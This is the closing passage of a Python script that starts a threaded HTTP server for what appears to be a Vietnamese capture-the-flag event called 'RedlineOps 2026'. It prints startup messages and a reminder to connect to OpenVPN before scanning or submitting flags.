    srv = ThreadingHTTPServer(("0.0.0.0", port), Handler)
    print(f"[*] RedlineOps 2026 đang chạy tại http://127.0.0.1:{port}")
    print("[*] Nhớ kết nối OpenVPN trước khi quét/nộp flag.")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\n[!] Dừng.")

if __name__ == "__main__":
    main()
